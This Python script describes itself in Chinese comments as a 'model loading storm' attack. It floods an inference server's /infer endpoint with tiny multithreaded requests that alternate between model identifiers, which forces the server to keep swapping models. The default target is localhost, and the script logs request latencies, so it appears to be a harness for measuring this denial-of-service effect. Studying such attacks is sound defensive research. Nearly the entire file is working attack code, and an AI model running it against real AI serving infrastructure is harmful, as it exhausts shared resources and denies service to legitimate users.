#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
模型加载风暴攻击脚本。
核心策略：
  - Prompt 极简（"Hi"）
  - max_tokens = 1
  - 循环请求至少两个不同模型标识符，迫使服务端频繁切换模型
"""

import argparse
import json
import threading
import time
import urllib.request


def do_request(host: str, model: str, client: str):
    url = f"{host}/infer"
    payload = json.dumps({
        "model": model,
        "prompt": "Hi",
        "max_tokens": 1,
        "client": client
    }).encode("utf-8")
    req = urllib.request.Request(
        url,
        data=payload,
        headers={"Content-Type": "application/json"},
        method="POST"
    )
    start = time.perf_counter()
    try:
        with urllib.request.urlopen(req, timeout=30) as resp:
            resp.read()
        latency = time.perf_counter() - start
        return {"status": "ok", "latency_ms": round(latency * 1000, 3)}
    except Exception as e:
        latency = time.perf_counter() - start
        return {"status": "error", "error": str(e), "latency_ms": round(latency * 1000, 3)}


def attacker_thread(host, models, duration, results, stop_event):
    idx = 0
    while not stop_event.is_set():
        model = models[idx % len(models)]
        idx += 1
        res = do_request(host, model, "attacker")
        res["model"] = model
        res["ts"] = time.time()
        results.append(res)
        # 极短间隔，模拟高频低成本请求
        time.sleep(0.05)


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--host", default="http://127.0.0.1:8080")
    parser.add_argument("--models", nargs="+", default=["Model_A", "Model_B"])
    parser.add_argument("--duration", type=int, default=60)
    parser.add_argument("--threads", type=int, default=5)
    parser.add_argument("--output", default="attack_results.json")
    args = parser.parse_args()

    results = []
    stop_event = threading.Event()
    threads = []
    print(f"[attack] 启动 {args.threads} 线程，目标模型={args.models}，持续 {args.duration}s")
    for _ in range(args.threads):
        t = threading.Thread(target=attacker_thread, args=(args.host, args.models, args.duration, results, stop_event))
        t.start()
        threads.append(t)

    time.sleep(args.duration)
    stop_event.set()
    for t in threads:
        t.join(timeout=5)

    with open(args.output, "w", encoding="utf-8") as f:
        json.dump(results, f, ensure_ascii=False, indent=2)

    ok = sum(1 for r in results if r["status"] == "ok")
    print(f"[attack] 结束：总请求={len(results)}，成功={ok}，结果保存到 {args.output}")


if __name__ == "__main__":
    main()
